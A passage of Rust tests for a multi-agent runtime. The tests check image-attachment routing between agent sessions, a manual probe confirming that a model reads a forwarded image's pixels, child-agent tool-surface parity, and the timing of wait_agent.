    let error = match refusal {
        Ok(_) => panic!("images from an unenrolled sender to a remote participant must be refused"),
        Err(error) => format!("{error:#}"),
    };
    assert!(
        error.contains("not enrolled"),
        "refusal should say why, got: {error}"
    );
    assert_eq!(
        workspaces
            .list_workspaces_for_participant(enrolled.participant_id)
            .await
            .unwrap()
            .len(),
        workspaces_before,
        "a refused image message must not leave a direct workspace behind"
    );

    store.attach_workspace(enrolled).await.unwrap();
    let routed = coordinator
        .route_workspace_participant_message_as(
            sender,
            elsewhere,
            "here is the failing frame",
            options,
            DeliveryMode::NextTurn,
        )
        .await
        .expect("an enrolled sender hands images to its relay");
    assert!(routed.relay_pending);
    let receipt = routed.receipt.expect("a relayed message has a receipt");
    let pending = workspaces
        .pending_message_events(receipt.workspace_id, elsewhere, 10)
        .await
        .unwrap();
    let WorkspaceEventKind::Message { message, .. } = &pending[0].0.kind else {
        panic!("expected the relayed message");
    };
    assert_eq!(message.body.attachments, attachments);
    scratch.discard().await;
}

/// The delivery path end to end on the real route: a same-host message must
/// reach the recipient's inbox carrying verified local files, and must still
/// do so on replay after the sender's original is gone. Those paths are what
/// session.rs hands to TeamPrompt, which is what becomes pixels.
#[tokio::test]
async fn a_same_host_message_delivers_verified_image_files_and_replays_without_the_original() {
    let directory = tempdir().unwrap();
    let (coordinator, sender, recipient, _store, scratch) =
        image_routing_fixture(directory.path()).await;

    let source = directory.path().join("frame.png");
    let original = sample_png();
    std::fs::write(&source, &original).unwrap();
    let options = TeamMessageOptions {
        attachments: capture_message_attachments(directory.path(), std::slice::from_ref(&source))
            .await
            .unwrap(),
        ..TeamMessageOptions::default()
    };

    let (inbox, receipt) = coordinator
        .persist_team_message(
            sender,
            recipient,
            "/root",
            "compare this against the baseline",
            crate::contract::PromptDelivery::Queue,
            DeliveryMode::NextTurn,
            options,
        )
        .await
        .expect("a same-host image message must route");
    assert!(receipt.is_some(), "the message should be durable");
    assert_eq!(inbox.attachments.len(), 1);
    assert_eq!(
        std::fs::read(&inbox.attachments[0]).unwrap(),
        original,
        "the recipient must receive the bytes the sender sent"
    );

    // Delete the sender's file: replay must not depend on it.
    std::fs::remove_file(&source).unwrap();
    let unread = coordinator
        .unread_messages_for_session(recipient)
        .await
        .unwrap();
    let replayed = unread
        .iter()
        .find(|message| message.message_id == inbox.message_id)
        .expect("the durable message must replay");
    assert_eq!(
        replayed.attachments.len(),
        1,
        "replay dropped the image instead of resolving it from the store"
    );
    assert_eq!(
        std::fs::read(&replayed.attachments[0]).unwrap(),
        original,
        "replay delivered different bytes than were captured"
    );
    scratch.discard().await;
}

/// Manual probe: prove a forwarded image reaches a recipient model as pixels.
///
/// Generate the image first, so the token exists ONLY in pixels and in the
/// assertion variable -- never in the prompt, the filename, or this source:
///   TOKEN=$(python3 -c "import secrets;print('BORG-VIS-'+secrets.token_hex(4).upper())")
///   python3 -c "
/// from PIL import Image, ImageDraw, ImageFont
/// import os
/// img=Image.new('RGB',(1024,256),'white'); d=ImageDraw.Draw(img)
/// f=ImageFont.truetype('/usr/share/fonts/TTF/JetBrainsMono-ExtraBold.ttf',72)
/// d.text((40,90), os.environ['TOKEN'], fill='black', font=f)
/// img.save('/tmp/borg-vision-probe.png')"
///   BORG_VISION_IMAGE=/tmp/borg-vision-probe.png BORG_VISION_TOKEN="$TOKEN" \
///   cargo test -p borg-agent-runtime --lib -- \
///     forwarded_image_reaches_the_recipient_model_as_pixels --ignored --nocapture
///
/// A random token is the whole point: a model that only infers "a white image
/// with text on it" fails, and nothing in the request tells it what to say.
/// Only reading the pixels produces the token.
///
/// SCOPE: this covers the new send_message capture/persist/resolve path plus a
/// real recipient model turn over the resolved bytes. It does NOT cover
/// session.rs's TeamPrompt-to-Prompt conversion or two-host routing.
///
/// The turn runs on the Claude subscription CLI path, not Borg's native
/// harness: `uses_native_harness` covers only Kimi, Glm, OpenRouter and
/// OpenAiCompatible, so a Claude turn goes through `run_borg_provider_turn`
/// and out to the Claude process. What this proves about image delivery is
/// therefore what that path does, which is also the path a real recipient
/// session uses.
#[tokio::test]
#[ignore]
async fn forwarded_image_reaches_the_recipient_model_as_pixels() {
    // Explicit and actionable: invoking this without the variables must fail
    // loudly rather than pass while proving nothing.
    let source = std::env::var("BORG_VISION_IMAGE").expect(
        "set BORG_VISION_IMAGE=/tmp/borg-vision-probe.png (see this test's doc comment for the \
         generator); running it without a real image would assert nothing",
    );
    let token = std::env::var("BORG_VISION_TOKEN").expect(
        "set BORG_VISION_TOKEN to the token rendered into BORG_VISION_IMAGE; without it this \
         test cannot tell pixels from a plausible guess",
    );
    assert!(
        std::env::var_os("ANTHROPIC_API_KEY").is_none(),
        "refusing to run: ANTHROPIC_API_KEY is set, which would bill the API instead of the \
         authenticated subscription",
    );

    let directory = tempdir().unwrap();
    let (coordinator, sender, recipient, store, scratch) =
        image_routing_fixture(directory.path()).await;

    // The test owns its copy, under a neutral name: the filename must not be
    // able to tell the model what the answer is.
    let owned = directory.path().join("forwarded-evidence.png");
    std::fs::copy(&source, &owned).expect("copy the probe image into the test's own temp path");

    let options = TeamMessageOptions {
        attachments: capture_message_attachments(directory.path(), std::slice::from_ref(&owned))
            .await
            .expect("capture the image through the send_message path"),
        ..TeamMessageOptions::default()
    };
    let digest = options.attachments[0].sha256.clone();

    let (inbox, receipt) = coordinator
        .persist_team_message(
            sender,
            recipient,
            "/root",
            "Attached image forwarded for visual verification.",
            crate::contract::PromptDelivery::Queue,
            DeliveryMode::NextTurn,
            options,
        )
        .await
        .expect("a same-host image message must route");
    assert!(receipt.is_some());
    assert_eq!(inbox.attachments.len(), 1);

    // Force the model to read what the store kept, not the sender's file.
    std::fs::remove_file(&owned).expect("remove the sender's copy");

    let autonomy: Option<std::sync::Arc<dyn crate::autonomy::AutonomyStore>> =
        store.autonomy_store().await.unwrap();
    let turn = crate::AgentTurn {
        session_id: recipient,
        prompt_cache_session_id: None,
        message_id: inbox.message_id,
        context_generation: 0,
        prior_native_context_tokens: None,
        provider: CodingProvider::Claude,
        provider_session_id: None,
        provider_fork_turn_id: None,
        cwd: directory.path().to_path_buf(),
        // The prompt must not name the token, or a model could answer without
        // ever decoding the image.
        prompt_delta: "Reply with only the exact text visible in the attached image.".to_string(),
        prompt: "Reply with only the exact text visible in the attached image. Output that text \
                 and nothing else."
            .to_string(),
        attachments: inbox.attachments.clone(),
        output_schema: None,
        model: Some("claude-opus-5".to_string()),
        effort: None,
        fast: None,
        ultrafast: None,
        response_language: crate::ResponseLanguage::Auto,
        permission_mode: PermissionMode::FullAccess,
        conversation: Vec::new(),
        // Deliberately nameless. Claude is not a native-harness provider, so
        // this turn keeps tools enabled and the server is written into the MCP
        // config handed to the Claude CLI -- which would then try to launch
        // whatever command it names. prepare_external_provider_mcp skips an
        // entry with an empty name, so nothing is advertised and nothing is
        // launched on the probe's behalf.
        agent_mcp_server: borg_provider::mcp::ExternalMcpServer::default(),
        agent_tools: AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            None,
            crate::LspService::new(directory.path()),
            CodingProvider::Claude,
            recipient,
            false,
            None,
            None,
            directory.path().to_path_buf(),
            None,
            autonomy,
            Some(store.clone() as std::sync::Arc<dyn crate::SessionStore>),
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        ),
        external_mcp_servers: Vec::new(),
        runtime_mcp_context: Default::default(),
        runtime_provider_context: None,
        extension_skill_roots: Vec::new(),
        extension_workflows: Vec::new(),
        extension_api: Default::default(),
        system_prompt_appendix: String::new(),
        declaration_base: None,
        request_prefix_base: None,
        system_prompt_override: None,
        prompt_context_base: Default::default(),
        answers_human: false,
        volatile_system_prompt_appendix: String::new(),
    };

    let (events, mut drain) = mpsc::channel(64);
    let pump = tokio::spawn(async move { while drain.recv().await.is_some() {} });
    let executor = crate::LocalAgentTurnExecutor::default();
    let result = crate::AgentTurnExecutor::execute(&executor, turn, events, None)
        .await
        .expect("one real vision turn");
    pump.abort();

    // Receipt, printed under --nocapture so the run is auditable.
    eprintln!("VISION RECEIPT provider=Claude model=claude-opus-5");
    eprintln!("VISION RECEIPT billing_path=claude_code_session (authenticated subscription)");
    eprintln!("VISION RECEIPT attachment_sha256={digest}");
    eprintln!(
        "VISION RECEIPT provider_session={:?}",
        result.provider_session_id
    );
    eprintln!("VISION RECEIPT literal_response={:?}", result.final_text);

    assert!(
        result.final_text.contains(&token),
        "the recipient model did not report the token rendered in the image; it saw no pixels. \
         literal response: {:?}",
        result.final_text
    );
    scratch.discard().await;
}

/// Records the attachments each turn actually received.
struct AttachmentRecordingExecutor {
    attachments: Arc<StdMutex<Vec<Vec<PathBuf>>>>,
}

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for AttachmentRecordingExecutor {
    async fn execute(
        &self,
        turn: crate::AgentTurn,
        _events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        self.attachments
            .lock()
            .expect("attachment lock")
            .push(turn.attachments.clone());
        Ok(crate::AgentTurnResult {
            provider_session_id: None,
            final_text: "noted".to_string(),
        })
    }
}

/// Images must survive all the way into the turn the model is given.
///
/// Delivery to a local subagent goes through send_prompt rather than the
/// control socket, and that path passed an empty attachment list, so a child
/// received the text of a message and none of its pictures -- the message
/// looked delivered and its evidence was silently gone. A real model would
/// have to be asked about an image it never received to notice. This asserts
/// on the turn itself, so the fake executor is enough to catch it.
#[tokio::test]
async fn images_sent_to_a_local_subagent_arrive_in_its_model_turn() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let seen = Arc::new(StdMutex::new(Vec::new()));
    let executor = AttachmentRecordingExecutor {
        attachments: Arc::clone(&seen),
    };
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        1,
        Arc::new(executor),
        store,
    )
    .unwrap();

    let spawned = coordinator
        .call_tool(
            "spawn_agent",
            json!({
                "action": "review evidence",
                "task_name": "reviewer",
                "message": "Stand by for evidence."
            }),
        )
        .await
        .unwrap();
    let child = Uuid::parse_str(spawned["session_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            if coordinator.get(child).await.unwrap().status == SubagentStatus::Ready {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the subagent should become ready");

    let source = directory.path().join("evidence.png");
    let original = sample_png();
    std::fs::write(&source, &original).unwrap();
    let before = seen.lock().expect("attachment lock").len();

    coordinator
        .call_tool(
            "send_message",
            json!({
                "target": "reviewer",
                "message": "Look at the attached frame.",
                "attachments": [source.to_str().unwrap()],
                // An idle child only QUEUES a plain message, so a turn would
                // never start and the assertion below would time out proving
                // nothing. Waking it is what makes the delivery observable.
                "wake": true,
            }),
        )
        .await
        .expect("sending an image to a local subagent must route");

    let delivered = tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            let recorded = seen.lock().expect("attachment lock").clone();
            if let Some(turn) = recorded.get(before)
                && !turn.is_empty()
            {
                return turn.clone();
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the subagent's turn must carry the forwarded image");

    assert_eq!(delivered.len(), 1);
    assert_eq!(
        std::fs::read(&delivered[0]).unwrap(),
        original,
        "the turn carried a file, but not the bytes that were sent"
    );
    scratch.discard().await;
}

/// participant:<id> is the ordinary way to address a discovered peer, and for
/// a peer with a session here it redirects to session routing. A guard placed
/// ahead of that redirect refused images to same-host peers that were
/// perfectly reachable, leaving forwarding working only through session:<UUID>
/// syntax. The images must survive the redirect.
#[tokio::test]
async fn images_reach_a_same_host_peer_through_ordinary_participant_addressing() {
    let directory = tempdir().unwrap();
    let (coordinator, sender, recipient, store, scratch) =
        image_routing_fixture(directory.path()).await;
    let recipient_participant = store
        .workspace_binding(recipient)
        .await
        .unwrap()
        .unwrap()
        .participant_id;

    let source = directory.path().join("frame.png");
    let original = sample_png();
    std::fs::write(&source, &original).unwrap();
    let options = TeamMessageOptions {
        attachments: capture_message_attachments(directory.path(), &[source])
            .await
            .unwrap(),
        ..TeamMessageOptions::default()
    };

    coordinator
        .route_workspace_participant_message_as(
            sender,
            recipient_participant,
            "compare this against the baseline",
            options,
            DeliveryMode::NextTurn,
        )
        .await
        .expect("a same-host peer addressed as a participant must accept images");

    let unread = coordinator
        .unread_messages_for_session(recipient)
        .await
        .unwrap();
    let delivered = unread
        .iter()
        .find(|message| !message.attachments.is_empty())
        .expect("the forwarded image must survive the participant redirect");
    assert_eq!(delivered.attachments.len(), 1);
    assert_eq!(
        std::fs::read(&delivered.attachments[0]).unwrap(),
        original,
        "the peer received a file, but not the bytes that were sent"
    );
    scratch.discard().await;
}

/// Absent host bindings mean "nothing recorded a host", which is not the same
/// as "same host". Treating missing information as local would forward images
/// to a recipient whose store cannot resolve them.
///
/// The sessions are deliberately in DIFFERENT workspaces, so admitting this
/// message would first create a direct workspace and give it members. That is
/// why the refusal has to precede it: the assertion here is not merely that no
/// message arrived, but that no workspace was brought into being for one.
#[tokio::test]
async fn images_are_refused_when_nothing_proves_the_recipient_shares_this_host() {
    let directory = tempdir().unwrap();
    let sender = Uuid::new_v4();
    let recipient = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    let human = crate::local_human_participant_id("Human");
    let workspace = {
        store
            .create_session_in_workspace(sender, Uuid::new_v4())
            .await
            .unwrap();
        store
            .create_session_in_workspace(recipient, Uuid::new_v4())
            .await
            .unwrap();
        store.workspace_store().await.unwrap().unwrap()
    };
    for (session, label) in [(sender, "Sender root"), (recipient, "Recipient root")] {
        let binding = store.workspace_binding(session).await.unwrap().unwrap();
        workspace
            .ensure_execution_workspace(
                binding.workspace_id,
                "separate project",
                human,
                "Human",
                session,
                label,
            )
            .await
            .unwrap();
    }
    // Deliberately no host recorded on either side, and the recipient is
    // neither a child of this coordinator nor a live local owner.
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        sender,
        launch(),
        1,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();

    let sender_participant = store
        .workspace_binding(sender)
        .await
        .unwrap()
        .unwrap()
        .participant_id;
    let workspaces_before = workspace
        .list_workspaces_for_participant(sender_participant)
        .await
        .unwrap()
        .len();

    let source = directory.path().join("frame.png");
    std::fs::write(&source, sample_png()).unwrap();
    let options = TeamMessageOptions {
        attachments: capture_message_attachments(directory.path(), &[source])
            .await
            .unwrap(),
        ..TeamMessageOptions::default()
    };

    let refusal = coordinator
        .persist_team_message(
            sender,
            recipient,
            "/root",
            "unproven recipient",
            crate::contract::PromptDelivery::Queue,
            DeliveryMode::NextTurn,
            options,
        )
        .await;
    match refusal {
        Ok(_) => panic!("an unproven recipient must not receive images"),
        Err(error) => assert!(
            format!("{error:#}").contains("enrolled host relay"),
            "unexpected error: {error:#}"
        ),
    }
    assert_eq!(
        workspace
            .list_workspaces_for_participant(sender_participant)
            .await
            .unwrap()
            .len(),
        workspaces_before,
        "a refused image message must not leave a direct workspace behind"
    );
    assert!(
        coordinator
            .unread_messages_for_session(recipient)
            .await
            .unwrap()
            .is_empty(),
        "a refused image message must leave no durable receipt"
    );
    scratch.discard().await;
}

/// A message with no images must serialize exactly as it did before the field
/// existed, so adding image forwarding does not rewrite every existing journal
/// row's shape.
#[test]
fn a_message_without_images_serializes_without_an_attachments_field() {
    let body = crate::WorkspaceMessageBody {
        text: "no images here".to_string(),
        mentions: Vec::new(),
        attachments: Vec::new(),
    };
    let encoded = serde_json::to_string(&body).expect("serialize body");
    assert!(
        !encoded.contains("attachments"),
        "an empty attachment list must not be written: {encoded}"
    );
}

/// Failure mode: a child surface drifting from the director surface. Three
/// ways it did: a child kept the parent yield and the consultation tools it
/// must not hold, a child silently lost a tool the director has (the
/// advertised surface was built with search off), and a tool present in both
/// carried a different schema for a child (spawn_agent advertised four
/// providers while the runtime admitted eleven, fixed in 5a38ea2).
#[test]
fn a_child_surface_is_the_director_surface_minus_the_documented_exceptions() {
    // The documented exceptions, by tool name.
    let exceptions = [
        "consult_model",
        "consult_peer",
        "rotate_peer",
        "update_agent_settings",
        "request_secret",
        "watch",
        "list_watchers",
        "await_watchers",
        "stop_watcher",
    ];
    let names = |surface| {
        agent_tool_specs_for_surface(CodingProvider::Codex, surface, None)
            .into_iter()
            .filter_map(|spec| spec["name"].as_str().map(str::to_owned))
            .collect::<Vec<_>>()
    };
    let normal = names(ToolSurface::director());
    assert!(normal.contains(&"watch".to_string()));
    assert!(!normal.contains(&"await_watchers".to_string()));
    let enabled = names(ToolSurface {
        watcher_yield: true,
        ..ToolSurface::director()
    });
    assert!(enabled.contains(&"await_watchers".to_string()));
    for provider in [
        CodingProvider::Codex,
        CodingProvider::Claude,
        CodingProvider::OpenRouter,
        CodingProvider::OpenAiCompatible,
    ] {
        let director = agent_tool_specs_for_surface(provider, ToolSurface::director(), None);
        let child =
            agent_tool_specs_for_surface(provider, ToolSurface::director().for_child(), None);
        let names = |specs: &[Value]| {
            specs
                .iter()
                .filter_map(|spec| spec["name"].as_str().map(str::to_owned))
                .collect::<Vec<_>>()
        };
        let director_names = names(&director);
        let expected = director_names
            .iter()
            .filter(|name| !exceptions.contains(&name.as_str()))
            .cloned()
            .collect::<Vec<_>>();
        assert_eq!(
            names(&child),
            expected,
            "{provider:?} child surface is not the director surface minus the documented exceptions"
        );
        // computer_use is kept but confined to a private display: only the
        // description and the display enum differ.
        let confined = child
            .iter()
            .find(|spec| spec["name"] == "computer_use")
            .expect("a child keeps private-display computer use");
        assert_eq!(
            confined["inputSchema"]["properties"]["display"]["enum"],
            json!(["private"])
        );
        for name in names(&child) {
            if name == "computer_use" {
                continue;
            }
            let in_director = director
                .iter()
                .find(|spec| spec["name"] == name.as_str())
                .expect("director surface has the tool");
            let in_child = child
                .iter()
                .find(|spec| spec["name"] == name.as_str())
                .expect("child surface has the tool");
            assert_eq!(
                in_director, in_child,
                "{provider:?} advertises {name} with a different schema for a child"
            );
        }
    }
}

async fn waiting_team() -> (
    tempfile::TempDir,
    crate::session_store::postgres::testing::ScratchDatabase,
    SubagentCoordinator,
    Uuid,
    Uuid,
) {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let worker = {
        let mut table = coordinator.table.lock().await;
        let worker = table.reserve("worker", &launch()).unwrap();
        table
            .entries
            .get_mut(&worker.session_id)
            .unwrap()
            .snapshot
            .status = SubagentStatus::Running;
        table
            .entries
            .get_mut(&worker.session_id)
            .unwrap()
            .snapshot
            .lifecycle = Some(SubagentLifecycle::Running);
        worker.session_id
    };
    bind_test_team(directory.path(), store.as_ref(), root, &[worker]).await;
    (directory, scratch, coordinator, root, worker)
}

/// Apply a child event to the table and publish it, as the child actor does.
async fn child_event(coordinator: &SubagentCoordinator, child: Uuid, kind: SessionEventKind) {
    let sequence = coordinator
        .get(child)
        .await
        .unwrap()
        .source
        .map_or(1, |source| source.child_sequence + 1);
    let event = SessionEvent::new(child, sequence, kind);
    update_from_session_event(&coordinator.table, child, &event).await;
    let _ = coordinator
        .activity_tx
        .send(SubagentActivity::SessionEvent {
            parent_session_id: coordinator.root_session_id,
            task_name: "worker".to_string(),
            event,
        });
}

// A nested parent's watch must seed current state, including after a child
// resumes, without granting permission to watch siblings or its own parent.
#[tokio::test]
async fn nested_agent_watch_seeds_current_owned_child_state() {
    let (directory, scratch, coordinator, root, parent) = waiting_team().await;
    let child = coordinator
        .table
        .lock()
        .await
        .reserve_as(parent, "child", &launch())
        .unwrap()
        .session_id;
    let sibling = coordinator
        .table
        .lock()
        .await
        .reserve("sibling", &launch())
        .unwrap()
        .session_id;
    let (tx, mut rx) = mpsc::channel(8);
    let watches =
        crate::watch::Watches::new(crate::native_process::ProcessManager::default(), tx, parent);
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        Some(coordinator.clone()),
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        parent,
        true,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    )
    .with_watches(watches.clone());
    for forbidden in [root, parent, sibling] {
        assert!(
            dispatcher
                .call(
                    "watch",
                    json!({"agents": [forbidden], "label": "forbidden"})
                )
                .await
                .is_err()
        );
    }
    for status in [
        SubagentStatus::Ready,
        SubagentStatus::Running,
        SubagentStatus::WaitingForApproval,
        SubagentStatus::Stopped,
        SubagentStatus::Failed,
    ] {
        coordinator
            .table
            .lock()
            .await
            .entries
            .get_mut(&child)
            .unwrap()
            .snapshot
            .status = status;
        coordinator
            .table
            .lock()
            .await
            .entries
            .get_mut(&child)
            .unwrap()
            .snapshot
            .lifecycle = Some(status.into());
        let result = dispatcher.call("watch", json!({"agents": [child], "label": "nested", "notify_on": if matches!(status, SubagentStatus::Stopped | SubagentStatus::Failed) { "exit" } else { "attention" }})).await.unwrap();
        assert_eq!(result["running"], json!(status == SubagentStatus::Running));
        if status == SubagentStatus::Running {
            assert!(
                rx.try_recv().is_err(),
                "resuming must replace the previous parked observation"
            );
            watches
                .observe_agent(
                    child,
                    crate::session::subject_life(SubagentLifecycle::Ready),
                    "child",
                )
                .await;
        }
        rx.try_recv()
            .expect("current child state settles the watch");
        assert!(
            rx.try_recv().is_err(),
            "one lifecycle notification per watch"
        );
    }
    scratch.discard().await;
}

// Aborting the parent runtime drops the nested capability future. Its durable
// Started event still needs a terminal pair or live/replayed UI spins forever.
#[tokio::test]
async fn aborted_nested_wait_emits_one_cancelled_completion() {
    let (directory, scratch, coordinator, root, _) = waiting_team().await;
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        Some(coordinator),
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        root,
        true,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let (events, mut rx) = mpsc::channel(8);
    dispatcher.set_turn_events(&events);
    let task = tokio::spawn(async move {
        dispatcher
            .call_from_command(
                "python-parent".into(),
                "wait_agent",
                json!({"timeout_ms": 1_800_000}),
                false,
                None,
            )
            .await
    });
    let started = tokio::time::timeout(Duration::from_secs(5), rx.recv())
        .await
        .unwrap()
        .unwrap();
    let SessionEventKind::ToolStarted {
        tool_call_id,
        parent_tool_call_id,
        ..
    } = started
    else {
        panic!("nested call must be announced");
    };
    assert_eq!(parent_tool_call_id.as_deref(), Some("python-parent"));
    task.abort();
    assert!(task.await.unwrap_err().is_cancelled());
    let ended = tokio::time::timeout(Duration::from_secs(5), rx.recv())
        .await
        .unwrap()
        .unwrap();
    assert!(matches!(ended, SessionEventKind::ToolCompleted {
        tool_call_id: ended_id, is_error: true, parent_tool_call_id, ..
    } if ended_id == tool_call_id && parent_tool_call_id.as_deref() == Some("python-parent")));
    assert!(rx.try_recv().is_err(), "completion must not be duplicated");
    scratch.discard().await;
}

// A nested wait that outlived its runtime_exec timed the call out, which
// stopped the worker and lost every name defined in it.
#[tokio::test]
async fn a_nested_wait_agent_returns_before_its_runtime_exec_times_out() {
    let (directory, scratch, coordinator, root, _) = waiting_team().await;
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        Some(coordinator),
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        root,
        true,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let waited = dispatcher
        .call(
            "runtime_exec",
            json!({"code": "marker = 42\nborg.wait_agent(timeout_ms=600000)", "timeout_ms": 6000}),
        )
        .await
        .unwrap();
    assert_eq!(waited["value"]["reason"], "timeout", "{waited}");
    assert!(
        waited["value"]["timeout_capped_ms"]
            .as_u64()
            .is_some_and(|cap| cap <= 1000),
        "{waited}"
    );
    let next = dispatcher
        .call("runtime_exec", json!({"code": "marker"}))
        .await
        .unwrap();
    assert_eq!(next["value"], 42);
    assert!(next.get("namespace_reset").is_none(), "{next}");
    scratch.discard().await;
}

#[tokio::test]
async fn wait_agent_blocks_until_a_child_finishes_and_reports_it_once() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    let waiting = {
        let coordinator = coordinator.clone();
        tokio::spawn(async move {
            coordinator
                .wait_for(root, Duration::from_secs(1800), WaitSignals::default())
                .await
        })
    };
    tokio::time::sleep(Duration::from_millis(200)).await;
    assert!(
        !waiting.is_finished(),
        "a working child must not end the wait"
    );
    let finished = Instant::now();
    child_event(
        &coordinator,
        worker,
        SessionEventKind::Message {
            message_id: Uuid::new_v4(),
            actor: crate::EventActor::Assistant,
            text: "done: 3 files fixed".to_string(),
            attachments: Vec::new(),
            status: MessageStatus::Complete,
            delivery: None,
        },
    )
    .await;
    child_event(
        &coordinator,
        worker,
        SessionEventKind::StatusChanged {
            status: SessionStatus::Ready,
            lifecycle: None,
            detail: None,
        },
    )
    .await;
    let result = tokio::time::timeout(Duration::from_secs(5), waiting)
        .await
        .expect("a finished child ends the wait promptly")
        .unwrap()
        .unwrap();
    assert!(finished.elapsed() < Duration::from_secs(3));
    assert_eq!(result["reason"], "child_settled");
    assert_eq!(result["changes"][0]["status"], "ready");
    assert_eq!(result["changes"][0]["final_text"], "done: 3 files fixed");
    assert_eq!(result["agents"][0]["task_name"], "/root/worker");

    // The same completion is not news on the next wait: before this fix every
    // later wait returned it immediately and parents fell back to sleeping.
    let again = coordinator
        .wait_for(root, Duration::from_millis(300), WaitSignals::default())
        .await
        .unwrap();
    assert_eq!(again["reason"], "timeout");
    assert_eq!(again["changes"], json!([]));
    assert_eq!(again["agents"], json!([]));
    assert_eq!(again["total_children"], 1);
    scratch.discard().await;
}

#[tokio::test]
async fn wait_agent_returns_on_a_child_report_and_on_waiting_input() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    let waiting = {
        let coordinator = coordinator.clone();
        tokio::spawn(async move {
            coordinator
                .wait_for(root, Duration::from_secs(1800), WaitSignals::default())
                .await
        })
    };
    tokio::time::sleep(Duration::from_millis(100)).await;
    coordinator
        .send_message_as(worker, "/root", "blocked on an API decision")
        .await
        .unwrap();
    let result = tokio::time::timeout(Duration::from_secs(5), waiting)
        .await
        .expect("a child report ends the wait promptly")
        .unwrap()
        .unwrap();
    assert_eq!(result["reason"], "child_message");
    assert_eq!(result["messages"][0]["from"], "/root/worker");
    assert_eq!(result["messages"][0]["text"], "blocked on an API decision");
    assert_eq!(result["agents"][0]["status"], "running");
    assert!(
        coordinator
            .unread_messages_for_session(root)
            .await
            .unwrap()
            .is_empty(),
        "a report wait_agent returned is read"
    );

    let (input, input_pending) = tokio::sync::watch::channel(false);
    let reported = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let waiting = {
        let reported = Arc::clone(&reported);
        let coordinator = coordinator.clone();
        tokio::spawn(async move {
            coordinator
                .wait_for(
                    root,
                    Duration::from_secs(1800),
                    WaitSignals {
                        cancel: None,
                        input_pending: Some(input_pending),
                        input_reported: Some(reported),
                    },
                )
                .await
        })
    };
    tokio::time::sleep(Duration::from_millis(100)).await;
    assert!(
        !waiting.is_finished(),
        "a delivered report is not reported twice"
    );
    input.send(true).unwrap();
    let result = tokio::time::timeout(Duration::from_secs(2), waiting)
        .await
        .expect("waiting human input ends the wait")
        .unwrap()
        .unwrap();
    assert_eq!(result["reason"], "input_pending");
    // The steer is still pending until the provider folds it. It must not
    // end each subsequent wait immediately just because the flag is still true.
    let again = coordinator
        .wait_for(
            root,
            Duration::from_millis(250),
            WaitSignals {
                cancel: None,
                input_pending: Some(input.subscribe()),
                input_reported: Some(Arc::clone(&reported)),
            },
        )
        .await
        .unwrap();
    assert_eq!(again["reason"], "timeout");
    input.send_replace(false);
    reported.store(false, std::sync::atomic::Ordering::Release);
    input.send_replace(true);
    let next = coordinator
        .wait_for(
            root,
            Duration::from_millis(250),
            WaitSignals {
                cancel: None,
                input_pending: Some(input.subscribe()),
                input_reported: Some(reported),
            },
        )
        .await
        .unwrap();
    assert_eq!(next["reason"], "input_pending");
    scratch.discard().await;
}

// A child has no root_inbox and may be waiting solely for a peer. Exercise
// its durable recipient inbox, including a report that arrives after polling
// the wait, without turning routine queue delivery into a tool interrupt.
#[tokio::test]
async fn childless_wait_reads_queued_peer_reports_before_and_during_the_wait() {
    for during_wait in [false, true] {
        let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
        coordinator
            .followup_task_as(worker, "/root", "please report progress")
            .await
            .unwrap();
        assert!(coordinator.is_awaiting_reply(worker));
        let (steer, _) = coordinator
            .persist_team_message(
                root,
                worker,
                "/root",
                "a separate new assignment",
                PromptDelivery::Steer,
                DeliveryMode::Boundary,
                TeamMessageOptions::default(),
            )
            .await
            .unwrap();
        let entered = Arc::new(tokio::sync::Notify::new());
        let start_wait = || {
            let coordinator = coordinator.clone();
            let entered = entered.clone();
            tokio::spawn(async move {
